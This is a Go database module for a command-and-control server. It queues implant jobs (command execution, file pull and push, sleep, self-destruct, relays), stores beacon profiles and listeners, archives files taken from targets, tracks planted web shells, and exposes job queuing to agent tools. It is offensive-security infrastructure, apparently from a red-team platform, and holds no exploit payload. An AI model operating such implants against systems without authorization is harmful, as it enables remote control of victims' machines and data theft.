package db

// C2 v2 store: typed jobs (exec/get_file/put_file/sleep/die), the per-implant
// malleable profile (jitter, user agent) and expiry, the listener manager rows
// and the file-transfer archive. See migrations/0047_c2_v2.sql.

import (
	"crypto/sha256"
	"database/sql"
	"encoding/hex"
	"fmt"
	"strings"
	"time"
	"unicode/utf8"
)

// Job kinds.
const (
	JobExec    = "exec"
	JobGetFile = "get_file"
	JobPutFile = "put_file"
	JobSleep   = "sleep"
	JobDie     = "die"
	JobRelayAdd = "relay_add"
	JobRelayDel = "relay_del"
)

// ImplantStatusDead marks an implant told to die (or past its expiry).
const ImplantStatusDead = "dead"

// MaxC2FileTransferBytes caps one put/get transfer (base64 text).
const MaxC2FileTransferBytes = 8 << 20

func validJobKind(k string) bool {
	return k == JobExec || k == JobGetFile || k == JobPutFile || k == JobSleep || k == JobDie || k == JobRelayAdd || k == JobRelayDel
}

// EnqueueC2JobKind queues a typed job. path is the target file for
// get_file/put_file; data is the base64 content of a put_file; cmd carries
// the exec command or the new sleep seconds for a sleep job.
func (d *DB) EnqueueC2JobKind(implantRowID int64, kind, cmd, path, data string) (*C2Job, error) {
	if kind == "" {
		kind = JobExec
	}
	if !validJobKind(kind) {
		return nil, fmt.Errorf("%w: unknown job kind %q", ErrImplantInvalid, kind)
	}
	command, err := shellText("command", cmd, MaxC2CommandRunes, kind == JobExec)
	if err != nil {
		return nil, err
	}
	p, err := shellText("path", path, 2048, kind == JobGetFile || kind == JobPutFile)
	if err != nil {
		return nil, err
	}
	if len(data) > MaxC2FileTransferBytes {
		return nil, fmt.Errorf("%w: file content exceeds the 8MB transfer cap", ErrImplantInvalid)
	}
	var j C2Job
	err = d.QueryRow(`INSERT INTO c2_jobs(implant_id, kind, command, path, data) VALUES ($1,$2,$3,$4,$5)
RETURNING id, implant_id, command, state, output, error, created_at`,
		implantRowID, kind, command, p, data).
		Scan(&j.ID, &j.ImplantID, &j.Command, &j.State, &j.Output, &j.Error, &j.CreatedAt)
	if err != nil {
		return nil, err
	}
	j.Kind = kind
	return &j, nil
}

// QueuedJob is a job handed to a beacon on checkin, with its typed fields.
type QueuedJob struct {
	ID   int64
	Kind string
	Cmd  string
	Path string
	Data string
}

// NextC2JobKind claims the oldest queued job of an implant.
func (d *DB) NextC2JobKind(implantRowID int64) (*QueuedJob, error) {
	var j QueuedJob
	err := d.QueryRow(`UPDATE c2_jobs SET state='sent', sent_at=now()
WHERE id = (SELECT id FROM c2_jobs WHERE implant_id=$1 AND state='queued' ORDER BY id LIMIT 1 FOR UPDATE SKIP LOCKED)
RETURNING id, kind, command, path, data`, implantRowID).
		Scan(&j.ID, &j.Kind, &j.Cmd, &j.Path, &j.Data)
	if err == sql.ErrNoRows {
		return nil, nil
	}
	if err != nil {
		return nil, err
	}
	return &j, nil
}

// FinishC2JobOutput records a job result; a get_file result is also archived
// in c2_files with its hash.
func (d *DB) FinishC2JobOutput(jobID, implantRowID int64, kind, path, output, errMsg string) error {
	state := JobDone
	if errMsg != "" {
		state = JobError
	}
	if len(output) > MaxC2OutputBytes {
		output = output[:MaxC2OutputBytes] + "\n…output truncated"
	}
	tx, err := d.Begin()
	if err != nil {
		return err
	}
	defer tx.Rollback() //nolint:errcheck
	if _, err := tx.Exec(`UPDATE c2_jobs SET state=$2, output=$3, error=$4, done_at=now() WHERE id=$1`,
		jobID, state, strings.ToValidUTF8(output, ""), strings.ToValidUTF8(errMsg, "")); err != nil {
		return err
	}
	if kind == JobGetFile && errMsg == "" && output != "" {
		sum := sha256.Sum256([]byte(output))
		_, err = tx.Exec(`INSERT INTO c2_files(implant_id, direction, path, sha256, bytes, content)
VALUES ($1,'in',$2,$3,$4,$5)`, implantRowID, path, hex.EncodeToString(sum[:]), int64(len(output)), output)
		if err != nil {
			return err
		}
	}
	return tx.Commit()
}

// ListC2Files returns the transferred files of an implant, newest first,
// without the content (GetC2File returns it).
func (d *DB) ListC2Files(implantRowID int64) ([]map[string]any, error) {
	rows, err := d.Query(`SELECT id, direction, path, sha256, bytes, created_at
FROM c2_files WHERE implant_id=$1 ORDER BY id DESC LIMIT 200`, implantRowID)
	if err != nil {
		return nil, err
	}
	defer rows.Close()
	out := []map[string]any{}
	for rows.Next() {
		var id, size int64
		var dir, p, sum string
		var at time.Time
		if err := rows.Scan(&id, &dir, &p, &sum, &size, &at); err != nil {
			return nil, err
		}
		out = append(out, map[string]any{"id": id, "direction": dir, "path": p, "sha256": sum, "bytes": size, "created_at": at})
	}
	return out, rows.Err()
}

// RelayAdd records a parent->child relay link (beacon ids).
func (d *DB) RelayAdd(parentID, childID string) error {
	if parentID == "" || childID == "" || parentID == childID {
		return fmt.Errorf("%w: relay needs two distinct beacon ids", ErrImplantInvalid)
	}
	_, err := d.Exec(`INSERT INTO c2_relays(parent_id, child_id) VALUES ($1,$2) ON CONFLICT DO NOTHING`, parentID, childID)
	return err
}

// RelayDel removes a relay link.
func (d *DB) RelayDel(parentID, childID string) error {
	_, err := d.Exec(`DELETE FROM c2_relays WHERE parent_id=$1 AND child_id=$2`, parentID, childID)
	return err
}

// RelaysOfParent lists the child beacon ids a parent forwards for.
func (d *DB) RelaysOfParent(parentID string) ([]string, error) {
	rows, err := d.Query(`SELECT child_id FROM c2_relays WHERE parent_id=$1 ORDER BY created_at`, parentID)
	if err != nil {
		return nil, err
	}
	defer rows.Close()
	out := []string{}
	for rows.Next() {
		var c string
		if err := rows.Scan(&c); err != nil {
			return nil, err
		}
		out = append(out, c)
	}
	return out, rows.Err()
}

// RelayParentsOf lists the parent beacon ids that carry a child.
func (d *DB) RelayParentsOf(childID string) ([]string, error) {
	rows, err := d.Query(`SELECT parent_id FROM c2_relays WHERE child_id=$1 ORDER BY created_at`, childID)
	if err != nil {
		return nil, err
	}
	defer rows.Close()
	out := []string{}
	for rows.Next() {
		var c string
		if err := rows.Scan(&c); err != nil {
			return nil, err
		}
		out = append(out, c)
	}
	return out, rows.Err()
}

// GetC2File returns one transferred file row with its base64 content.
func (d *DB) GetC2File(fileID int64) (map[string]any, error) {
	var id, impl, size int64
	var dir, p, sum, content string
	var at time.Time
	err := d.QueryRow(`SELECT id, implant_id, direction, path, sha256, bytes, content, created_at
FROM c2_files WHERE id=$1`, fileID).Scan(&id, &impl, &dir, &p, &sum, &size, &content, &at)
	if err == sql.ErrNoRows {
		return nil, ErrJobNotFound
	}
	if err != nil {
		return nil, err
	}
	return map[string]any{"id": id, "implant_id": impl, "direction": dir, "path": p,
		"sha256": sum, "bytes": size, "content": content, "created_at": at}, nil
}

// SetC2ImplantProfile updates the malleable profile fields of an implant.
func (d *DB) SetC2ImplantProfile(id int64, jitter int, userAgent string, sleep int, expiresAt *time.Time) error {
	if jitter < 0 || jitter > 90 {
		return fmt.Errorf("%w: jitter must be 0-90 percent", ErrImplantInvalid)
	}
	if userAgent != "" && utf8.RuneCountInString(userAgent) > 512 {
		return fmt.Errorf("%w: user agent too long", ErrImplantInvalid)
	}
	if sleep <= 0 {
		sleep = 60
	}
	_, err := d.Exec(`UPDATE c2_implants SET jitter_seconds=$2, user_agent=$3, sleep_seconds=$4, expires_at=$5 WHERE id=$1`,
		id, jitter, userAgent, sleep, expiresAt)
	return err
}

// SetC2ImplantStatus flips an implant's status.
func (d *DB) SetC2ImplantStatus(id int64, status string) error {
	switch status {
	case ImplantStatusBuilt, ImplantStatusOnline, ImplantStatusStale, ImplantStatusDead:
	default:
		return fmt.Errorf("%w: unknown status %q", ErrImplantInvalid, status)
	}
	_, err := d.Exec(`UPDATE c2_implants SET status=$2 WHERE id=$1`, id, status)
	return err
}

// ---------------------------------------------------------------------------
// Listeners
// ---------------------------------------------------------------------------

// C2Listener is one HTTP(S) beacon listener the server runs.
type C2Listener struct {
	ID        int64     `json:"id"`
	Name      string    `json:"name"`
	Bind      string    `json:"bind"`
	Port      int       `json:"port"`
	TLS       bool      `json:"tls"`
	CertPEM   string    `json:"-"`
	KeyPEM    string    `json:"-"`
	Status    string    `json:"status"`
	Error     string    `json:"error"`
	Checkins  int64     `json:"checkins"`
	CreatedAt time.Time `json:"created_at"`
	UpdatedAt time.Time `json:"updated_at"`
}

const listenerCols = `id, name, bind, port, tls, cert_pem, key_pem, status, error, checkins, created_at, updated_at`

func scanC2Listener(row interface{ Scan(...any) error }) (*C2Listener, error) {
	var l C2Listener
	err := row.Scan(&l.ID, &l.Name, &l.Bind, &l.Port, &l.TLS, &l.CertPEM, &l.KeyPEM,
		&l.Status, &l.Error, &l.Checkins, &l.CreatedAt, &l.UpdatedAt)
	if err == sql.ErrNoRows {
		return nil, nil
	}
	if err != nil {
		return nil, err
	}
	return &l, nil
}

// CreateC2Listener inserts a listener row (status 'stopped'; the caller starts it).
func (d *DB) CreateC2Listener(name, bind string, port int, useTLS bool, certPEM, keyPEM string) (*C2Listener, error) {
	if port < 1 || port > 65535 {
		return nil, fmt.Errorf("%w: port must be 1-65535", ErrImplantInvalid)
	}
	if bind == "" {
		bind = "0.0.0.0"
	}
	name, err := shellText("name", name, 200, false)
	if err != nil {
		return nil, err
	}
	var id int64
	err = d.QueryRow(`INSERT INTO c2_listeners(name, bind, port, tls, cert_pem, key_pem) VALUES ($1,$2,$3,$4,$5,$6) RETURNING id`,
		name, bind, port, useTLS, certPEM, keyPEM).Scan(&id)
	if err != nil {
		return nil, err
	}
	return d.GetC2Listener(id)
}

// GetC2Listener returns nil when absent.
func (d *DB) GetC2Listener(id int64) (*C2Listener, error) {
	return scanC2Listener(d.QueryRow(`SELECT `+listenerCols+` FROM c2_listeners WHERE id=$1`, id))
}

// ListC2Listeners returns every listener row.
func (d *DB) ListC2Listeners() ([]*C2Listener, error) {
	rows, err := d.Query(`SELECT ` + listenerCols + ` FROM c2_listeners ORDER BY id`)
	if err != nil {
		return nil, err
	}
	defer rows.Close()
	out := []*C2Listener{}
	for rows.Next() {
		l, err := scanC2Listener(rows)
		if err != nil {
			return nil, err
		}
		out = append(out, l)
	}
	return out, rows.Err()
}

// SetC2ListenerStatus records a listener's runtime state and last error.
func (d *DB) SetC2ListenerStatus(id int64, status, errMsg string, checkins int64) error {
	_, err := d.Exec(`UPDATE c2_listeners SET status=$2, error=$3, checkins=$4 WHERE id=$1`, id, status, errMsg, checkins)
	return err
}

// DeleteC2Listener removes the row; the caller stops the goroutine first.
func (d *DB) DeleteC2Listener(id int64) (bool, error) {
	res, err := d.Exec(`DELETE FROM c2_listeners WHERE id=$1`, id)
	if err != nil {
		return false, err
	}
	n, _ := res.RowsAffected()
	return n > 0, nil
}

// ---------------------------------------------------------------------------
// Web shell verification
// ---------------------------------------------------------------------------

// MarkWebShellVerified records the result of re-reading the shell off the
// target and comparing it to the registered payload.
func (d *DB) MarkWebShellVerified(id int64, ok bool) error {
	_, err := d.Exec(`UPDATE web_shells SET last_verified_at=now(), last_verify_ok=$2 WHERE id=$1`, id, ok)
	return err
}

// ---------------------------------------------------------------------------
// ExplorationStore facade additions (agent tools)
// ---------------------------------------------------------------------------

// EnqueueC2JobKindFor queues a typed job from an agent.
func (s *ExplorationStore) EnqueueC2JobKindFor(implantRowID int64, kind, cmd, path, data string) (*C2Job, error) {
	return s.db.EnqueueC2JobKind(implantRowID, kind, cmd, path, data)
}

// RecordC2File archives one file transfer row (direction 'out' for a push to
// the target; 'in' rows are written when a get_file result arrives).
func (d *DB) RecordC2File(implantRowID int64, direction, path, contentB64 string) error {
	if direction != "in" && direction != "out" {
		return fmt.Errorf("%w: direction must be in or out", ErrImplantInvalid)
	}
	sum := sha256.Sum256([]byte(contentB64))
	_, err := d.Exec(`INSERT INTO c2_files(implant_id, direction, path, sha256, bytes, content)
VALUES ($1,$2,$3,$4,$5,$6)`, implantRowID, direction, path, hex.EncodeToString(sum[:]), int64(len(contentB64)), contentB64)
	return err
}
